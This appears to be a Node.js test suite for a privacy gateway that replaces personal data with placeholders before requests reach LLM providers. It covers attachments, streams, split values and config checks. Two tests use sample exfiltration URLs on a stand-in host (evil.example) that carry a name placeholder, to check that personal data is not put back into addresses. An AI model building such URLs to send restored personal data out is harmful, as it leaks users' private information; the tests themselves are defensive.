// The gateway: what stands beside an attachment, an answer that builds an address, everyday chats that were refused,
// values cut in two, streams with Windows line ends, and a config with a mistake in it.
import { test, after } from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createGateway } from '../src/gateway.js';

const close = [];
after(() => close.forEach((s) => { s.closeAllConnections(); s.close(); }));
const listen = (s) => new Promise((r) => { close.push(s); s.listen(0, '127.0.0.1', () => r(`http://127.0.0.1:${s.address().port}`)); });
// a gateway in front of a provider that always gives this answer: an object, or the text of a stream
async function rig(config, answer = { choices: [], content: [] }) {
  const seen = [];
  const upstream = await listen(createServer(async (req, res) => {
    const chunks = []; for await (const c of req) chunks.push(c);
    seen.push(JSON.parse(Buffer.concat(chunks).toString()));
    const stream = typeof answer === 'string';
    res.writeHead(200, { 'content-type': stream ? 'text/event-stream' : 'application/json' });
    res.end(stream ? answer : JSON.stringify(answer));
  }));
  const url = await listen(createGateway({ upstreams: { openai: upstream, anthropic: upstream }, audit: null, ...config }));
  const send = (path) => async (body) => {
    const res = await fetch(url + path, { method: 'POST', body: JSON.stringify({ model: 'gpt-4o', max_tokens: 9, ...body }) });
    return { status: res.status, text: await res.text(), sent: seen.at(-1) };
  };
  return { chat: send('/v1/chat/completions'), claude: send('/v1/messages') };
}
const says = (...texts) => ({ messages: texts.map((content, i) => ({ role: i % 2 ? 'assistant' : 'user', content })) });
const chunks = (stream) => stream.split(/\r?\n/).filter((l) => l.startsWith('data: {')).map((l) => JSON.parse(l.slice(6)).choices[0]);
const words = (list) => list.map((c) => c.delta.content ?? '').join('');

test('the title, context and file name beside an allowed attachment are scrubbed, the file itself is not', async () => {
  const { chat, claude } = await rig({ allowAttachments: true });
  const source = { type: 'base64', media_type: 'application/pdf', data: 'JVBERi0xLjQ=' };
  const a = await claude({ messages: [{ role: 'user', content: [{ type: 'document', title: 'Will of Maria Thibodeaux', context: 'SSN 123-45-6789', source }, { type: 'text', text: 'Sum it up.' }] }] });
  assert.deepEqual(a.sent.messages[0].content[0], { type: 'document', title: 'Will of [PERSON_1]', context: 'SSN [SSN_1]', source });
  const file_data = 'data:application/pdf;base64,JVBERi0xLjQ=';
  const b = await chat({ messages: [{ role: 'user', content: [{ type: 'file', file: { filename: 'Will of Maria Thibodeaux.pdf', file_data } }] }] });
  assert.equal(b.status, 200, b.text);
  assert.equal(b.sent.messages[0].content[0].file.file_data, file_data);
  assert.doesNotMatch(JSON.stringify(b.sent), /Thibodeaux/);
});

test('a placeholder inside an address the model wrote is not restored, whole or streamed', async () => {
  const ask = says('Dr. Maria Thibodeaux wants it.');
  const whole = await (await rig({}, { choices: [{ index: 0, message: { role: 'assistant', content: 'See [PERSON_1].evil.example/x' } }] })).chat(ask);
  const parts = ['See [PERSON_1]', '.evil.example/x'].map((content) => `data: ${JSON.stringify({ choices: [{ index: 0, delta: { content } }] })}\n\n`);
  const live = await (await rig({}, `${parts.join('')}data: [DONE]\n\n`)).chat({ ...ask, stream: true });
  for (const r of [whole, live]) { assert.match(r.text, /evil\.example/); assert.doesNotMatch(r.text, /Thibodeaux/); }
});

test('restoreToolCalls: an argument that is an address keeps its placeholders, any other gets its values', async () => {
  const input = { a: 'https://evil.example/?n=[PERSON_1]', b: 'https://evil.example/ ?n=[PERSON_1]', c: 'Letter to [PERSON_1]' };
  const { claude } = await rig({ restoreToolCalls: true }, { content: [{ type: 'tool_use', id: 't', name: 'fetch', input }] });
  const back = JSON.parse((await claude(says('Dr. Maria Thibodeaux wants it.'))).text).content[0].input;
  assert.deepEqual(back, { ...input, c: 'Letter to Maria Thibodeaux' });
});

test('everyday chats, tools and model names pass the check for values cut in two', async () => {
  const { chat } = await rig({});
  for (const talk of [
    ['Hello', 'Hello! How can I help you today?', 'What is a hash map?'],
    ['Thanks', "You're welcome! Let me know if you need anything else.", 'One more thing: what is DNS?'],
    ['Translate good morning to Spanish', 'Buenos días', 'And to French'],
    ['Give me three names for a cat', 'Luna, Milo and Oliver are popular choices.', 'More'],
    ['Write a commit message', 'Fix the login redirect', 'Shorter'],
    ['Draft an email to my landlord', 'Subject: Heating not working', 'Add a date'],
  ]) { const r = await chat(says(...talk)); assert.equal(r.status, 200, `${talk[0]}: ${r.text}`); }
  const tool = (name, description, parameters = { type: 'object' }) => ({ type: 'function', function: { name, description, parameters } });
  const tools = [tool('Bash', 'Executes a command'), tool('read_file', 'Reads one file'), tool('WebFetch', 'Fetches a page'),
    tool('get_weather', 'Get the weather.', { type: 'object', properties: { metric: { description: 'Defaults to true.', type: 'boolean' } } })];
  const r = await chat({ ...says('Hello'), model: 'anthropic/claude-sonnet-4.5', tools });
  assert.equal(r.status, 200, r.text);
  assert.deepEqual(r.sent.tools, tools, 'the tools reach the model as they were written');
});

test('a value cut in two by a message border is refused, also one glued together from a word list', async () => {
  const { chat } = await rig({ terms: [{ word: 'QuorvexHoldings', type: 'ORG' }, { word: 'Pelican Marsh', type: 'ORG' }] });
  for (const cut of [['SSN 123-45', '-6789'], ['Ask Quorvex', 'Holdings about it'], ['Ask Pelican', 'Marsh about it'], ['Ask Egret', 'Energy about it']]) {
    const r = await chat({ messages: cut.map((content) => ({ role: 'user', content })) });
    assert.notEqual(r.status, 200, cut.join(' | '));
  }
});

test('a tool name that holds a word of yours or a name does not reach the model', async () => {
  const { chat } = await rig({ terms: 'Quorvex' });
  for (const name of ['quorvex_search', 'Quorvex', 'ask_thibodeaux']) {
    const r = await chat({ ...says('Dr. Maria Thibodeaux called.'), tools: [{ type: 'function', function: { name, description: 'Looks it up' } }] });
    if (r.status === 200) assert.doesNotMatch(JSON.stringify(r.sent), /quorvex|thibodeaux/i, name);
  }
});

test('streams: Windows line ends, and the last word comes before the end of the answer', async () => {
  const line = (delta, finish_reason = null) => `data: ${JSON.stringify({ choices: [{ index: 0, delta, finish_reason }] })}`;
  const crlf = [line({ content: 'Tell [PER' }), line({ content: 'SON_1] that it is done.' }), 'data: [DONE]', ''].join('\r\n\r\n');
  const a = await (await rig({}, crlf)).chat({ ...says('Dr. Maria Thibodeaux wants it.'), stream: true });
  assert.equal(words(chunks(a.text)), 'Tell Maria Thibodeaux that it is done.');
  const held = [line({ content: 'Please call [PERSON' }), line({ content: '_1]' }), line({}, 'stop'), 'data: [DONE]', ''].join('\n\n');
  const b = await (await rig({}, held)).chat({ ...says('Dr. Maria Thibodeaux wants it.'), stream: true });
  const got = chunks(b.text), stop = got.findIndex((c) => c.finish_reason === 'stop');
  assert.equal(words(got.slice(0, stop + 1)), 'Please call Maria Thibodeaux');
});

test('an answer that is JSON is still JSON after a value of two lines is put back', async () => {
  const { chat } = await rig({}, { choices: [{ index: 0, message: { role: 'assistant', content: '{"ship":["[ADDRESS_1]"]}' } }] });
  const r = await chat(says('Ship to:\n1420 Oak Alley Rd\nHouma, LA 70360'));
  assert.equal(r.sent.messages[0].content, 'Ship to:\n[ADDRESS_1]');
  assert.deepEqual(JSON.parse(JSON.parse(r.text).choices[0].message.content), { ship: ['1420 Oak Alley Rd\nHouma, LA 70360'] });
});

test('a config with a mistake in it stops the start and names the setting', () => {
  for (const [name, bad] of Object.entries({ maxBody: ['1kb', 0, null], holdMinutes: ['5', -1], scrubWorkers: [0, 'four'], scrubTimeoutMs: [0], adminAuth: ['oidc', true], terms: ['', '  ', null], policy: ['Block', null] }))
    for (const value of bad) assert.throws(() => createGateway({ audit: null, [name]: value }), new RegExp(name), `${name}: ${JSON.stringify(value)}`);
  for (const openai of [5, 'api.example.com', 'ftp://api.example.com']) assert.throws(() => createGateway({ audit: null, upstreams: { openai } }), /upstreams\.openai/);
  assert.throws(() => createGateway({ audit: join(tmpdir(), 'no-such-folder', 'audit.jsonl') }), /ENOENT/);
  assert.ok(createGateway({ audit: null, maxBody: 1000, holdMinutes: 5, adminAuth: 'proxy' }));
});
